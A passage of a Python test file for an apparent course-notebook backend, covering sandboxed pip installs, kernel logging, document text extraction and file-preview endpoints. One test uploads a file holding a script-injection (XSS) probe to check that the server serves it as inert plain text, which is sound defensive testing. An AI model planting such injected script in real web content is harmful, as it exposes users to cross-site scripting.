            "class _FakePopen:\n"
            "    def __init__(self, argv, **kw):\n"
            "        _captured.append((argv, kw.get('shell')))\n"
            "        self.stdout = _io.StringIO('Collecting ls-demo-pkg>=2.0\\nSuccessfully installed ls-demo-pkg\\n')\n"
            "        self.stderr = _io.StringIO('')\n"
            "        self.returncode = 0\n"
            "    def wait(self, timeout=None):\n"
            "        return 0\n"
            "_orig_popen = _sp.Popen\n"
            "_sp.Popen = _FakePopen\n"
            "try:\n"
            "    %pip install -q ls-demo-pkg>=2.0\n"
            "finally:\n"
            "    _sp.Popen = _orig_popen\n"
            "print('CAPTURED:', _captured[0][1], ' '.join(_captured[0][0]))\n",
        )
        assert res_safe["status"] == "ok", f"Safe pip install failed: {res_safe}"
        out_txt = "".join("".join(o.get("text", [])) for o in res_safe["outputs"] if o["output_type"] == "stream")
        assert "CAPTURED: False" in out_txt
        assert "-m pip install" in out_txt
        assert "ls-demo-pkg>=2.0 --target" in out_txt
        assert "[pip] Installing ls-demo-pkg>=2.0..." in out_txt
        assert "Successfully installed ls-demo-pkg" in out_txt
    finally:
        ks = colab_kernel_manager._sessions.pop(sid, None)
        if ks:
            ks.shutdown()


def test_pip_install_skips_already_satisfied_and_uses_shared_cache_and_extended_timeout(monkeypatch, caplog):
    from backend.colab_kernel_service import (
        COLAB_PIP_CACHE_DIR,
        DEFAULT_CELL_TIMEOUT_SEC,
        PIP_CELL_TIMEOUT_SEC,
        _build_kernel_env,
        _resolve_cell_timeout,
    )
    import backend.colab_kernel_service as cks

    # 1. Timeout auto-extension for pip cells only when using default timeout
    assert _resolve_cell_timeout("!pip install -q medmnist torchsummary\nimport os", DEFAULT_CELL_TIMEOUT_SEC) == PIP_CELL_TIMEOUT_SEC
    assert _resolve_cell_timeout("%pip install torch", 25) == 25
    assert _resolve_cell_timeout("print('hello')", DEFAULT_CELL_TIMEOUT_SEC) == DEFAULT_CELL_TIMEOUT_SEC

    # 2. Shared PIP_CACHE_DIR in kernel env
    env = _build_kernel_env("/tmp/lecturescribe_colab/test_cache_env_check")
    assert env["PIP_CACHE_DIR"] == COLAB_PIP_CACHE_DIR

    # 3. Pre-installed package (numpy) is skipped immediately without invoking Popen
    sid = "colab_test_pip_skip_and_logs_01"
    monkeypatch.setattr(cks, "EXEC_HEARTBEAT_LOG_SEC", 0.25)
    caplog.set_level("INFO", logger="lecturescribe.colab_kernel")
    try:
        res_skip = colab_kernel_manager.execute_cell(
            sid,
            "import subprocess as _sp\n"
            "_called = False\n"
            "def _fail_popen(*a, **kw):\n"
            "    global _called; _called = True\n"
            "    raise AssertionError('Popen should not be called for already-installed numpy')\n"
            "_orig = _sp.Popen\n"
            "_sp.Popen = _fail_popen\n"
            "try:\n"
            "    !pip install -q numpy\n"
            "finally:\n"
            "    _sp.Popen = _orig\n"
            "print('POPEN_CALLED:', _called)\n",
        )
        assert res_skip["status"] == "ok", f"Skip test failed: {res_skip}"
        out_txt = "".join("".join(o.get("text", [])) for o in res_skip["outputs"] if o["output_type"] == "stream")
        assert "[pip] Already satisfied in runtime: numpy" in out_txt
        assert "POPEN_CALLED: False" in out_txt

        # 4. Streaming cell emits heartbeat log while running and structured start/done logs
        events = list(colab_kernel_manager.execute_cell_stream(sid, "import time\ntime.sleep(0.45)\nprint('heartbeat_ok')"))
        done = [e for e in events if e.get("type") == "done"]
        assert done and done[0]["status"] == "ok"
        assert any("state=exec_start" in rec.message for rec in caplog.records)
        assert any("state=exec_heartbeat" in rec.message for rec in caplog.records)
        assert any("state=exec_done" in rec.message for rec in caplog.records)

        # 5. Carriage-return progress bars (tqdm) collapse cleanly to the final state per line
        res_cr = colab_kernel_manager.execute_cell(
            sid,
            "import sys\nsys.stderr.write('  0%|   |\\r 50%|###|\\r100%|###| 19.7M/19.7M\\n')\n",
        )
        assert res_cr["status"] == "ok"
        stderr_txt = "".join(
            "".join(o.get("text", []))
            for o in res_cr["outputs"]
            if o["output_type"] == "stream" and o.get("name") == "stderr"
        )
        assert stderr_txt == "100%|###| 19.7M/19.7M\n"
    finally:
        ks = colab_kernel_manager._sessions.pop(sid, None)
        if ks:
            ks.shutdown()


def _make_minimal_docx_bytes(paragraphs):
    import io as _io
    import zipfile as _zipfile

    body = "".join(f"<w:p><w:r><w:t>{p}</w:t></w:r></w:p>" for p in paragraphs)
    xml = (
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
        f"<w:body>{body}</w:body></w:document>"
    )
    buf = _io.BytesIO()
    with _zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("word/document.xml", xml.encode("utf-8"))
    return buf.getvalue()


def _make_blank_pdf_bytes():
    import io as _io
    import pypdf

    writer = pypdf.PdfWriter()
    writer.add_blank_page(width=200, height=200)
    buf = _io.BytesIO()
    writer.write(buf)
    return buf.getvalue()


def test_dataset_schema_context_extracts_pdf_and_docx_and_handles_scanned_pdf(monkeypatch):
    import backend.slide_parser as sp

    sid = "colab_test_doc_extract_01"
    blank_pdf = _make_blank_pdf_bytes()
    docx_bytes = _make_minimal_docx_bytes(["Assignment 10 Brief", "Run a two-sample t-test on D and E."])

    monkeypatch.setattr(
        sp,
        "parse_slide_document",
        lambda raw, filename="": (
            [{"slide_number": 1, "title": "Assignment 10", "text": "Compute mean, median, and Z-test for A.", "notes": "", "links": []}]
            if filename == "Assignment_10.pdf"
            else []
        ),
    )

    try:
        upload_session_file(sid, "Stats 101", "Assignment_10.pdf", b"%PDF-1.4 mock text pdf")
        upload_session_file(sid, "Stats 101", "Scanned_Scan.pdf", blank_pdf)
        upload_session_file(sid, "Stats 101", "Notes.docx", docx_bytes)

        ctx = get_dataset_schema_context(sid)
        assert "#### Workspace Document Content: `Assignment_10.pdf`" in ctx
        assert "Compute mean, median, and Z-test for A." in ctx
        assert "#### Workspace Document Content: `Notes.docx`" in ctx
        assert "Run a two-sample t-test on D and E." in ctx
        assert "#### Workspace Document Content: `Scanned_Scan.pdf`" in ctx
        assert "No selectable text could be extracted" in ctx
    finally:
        for fn in ("Assignment_10.pdf", "Scanned_Scan.pdf", "Notes.docx"):
            delete_session_file(sid, "Stats 101", fn)


def test_workspace_file_preview_and_inline_endpoints_and_chat_pdf_grounding(monkeypatch):
    import backend.slide_parser as sp

    captured = []
    monkeypatch.setattr(
        "backend.assignment_studio_service._call_studio_llm",
        lambda system_prompt, user_prompt, **kw: captured.append((system_prompt, user_prompt)) or json.dumps({"reply": "I read Assignment_10.pdf.", "actions": []}),
    )
    monkeypatch.setattr(
        sp,
        "parse_slide_document",
        lambda raw, filename="": [
            {"slide_number": 1, "title": "Assignment 10", "text": "Task 1: Z-test on A with sigma=10.", "notes": "", "links": []}
        ] if filename.endswith(".pdf") else [],
    )

    init = client.post(
        "/api/course/Stats%20101/assignments/studio/notebook/new",
        json={"title": "Stats_Lab.ipynb", "force_new": True},
    ).json()
    sid = init["session_id"]

    try:
        upload_session_file(sid, "Stats 101", "Assignment_10.pdf", b"%PDF-1.4 fake pdf")
        upload_session_file(sid, "Stats 101", "data.csv", b"A,B\n51.2,70\n49.8,72\n")
        upload_session_file(sid, "Stats 101", "notes.md", b"# Lab Notes\nUse $\\alpha = 0.05$.")
        upload_session_file(sid, "Stats 101", "unsafe.html", b"<script>alert(1)</script>")

        # 1. PDF preview endpoint
        pdf_prev = client.get(f"/api/course/Stats%20101/assignments/studio/{sid}/notebook/files/Assignment_10.pdf/preview")
        assert pdf_prev.status_code == 200
        pdf_data = pdf_prev.json()
        assert pdf_data["kind"] == "pdf"
        assert pdf_data["has_text_layer"] is True
        assert "Task 1: Z-test on A with sigma=10." in pdf_data["content"]

        # 2. CSV dataset table preview endpoint
        csv_prev = client.get(f"/api/course/Stats%20101/assignments/studio/{sid}/notebook/files/data.csv/preview")
        assert csv_prev.status_code == 200
        csv_data = csv_prev.json()
        assert csv_data["kind"] == "table"
        assert csv_data["columns"] == ["A", "B"]
        assert csv_data["total_rows"] == 2
        assert csv_data["rows"][0] == ["51.2", "70"]

        # 3. Markdown note preview endpoint
        md_prev = client.get(f"/api/course/Stats%20101/assignments/studio/{sid}/notebook/files/notes.md/preview")
        assert md_prev.status_code == 200
        assert md_prev.json()["kind"] == "markdown"
        assert "# Lab Notes" in md_prev.json()["content"]

        # 4. Inline PDF & XSS-safe HTML headers
        inline_pdf = client.get(f"/api/course/Stats%20101/assignments/studio/{sid}/notebook/files/Assignment_10.pdf?inline=true")
        assert inline_pdf.status_code == 200
        assert inline_pdf.headers["content-type"].startswith("application/pdf")
        assert "inline" in inline_pdf.headers["content-disposition"]
        assert inline_pdf.headers["x-content-type-options"] == "nosniff"

        inline_html = client.get(f"/api/course/Stats%20101/assignments/studio/{sid}/notebook/files/unsafe.html?inline=true")
        assert inline_html.status_code == 200
        assert inline_html.headers["content-type"].startswith("text/plain")

        # 5. Missing file returns 404
        missing = client.get(f"/api/course/Stats%20101/assignments/studio/{sid}/notebook/files/nope.pdf/preview")
        assert missing.status_code == 404

        # 6. Notebook chat receives extracted PDF text in user_prompt
        chat_res = client.post(
            f"/api/course/Stats%20101/assignments/studio/{sid}/notebook/chat",
            json={"message": "Read the uploaded PDF and summarize it.", "cells": [], "chat_history": []},
        )
        assert chat_res.status_code == 200
        assert captured
        assert "Task 1: Z-test on A with sigma=10." in captured[-1][1]
    finally:
        for fn in ("Assignment_10.pdf", "data.csv", "notes.md", "unsafe.html"):
            delete_session_file(sid, "Stats 101", fn)

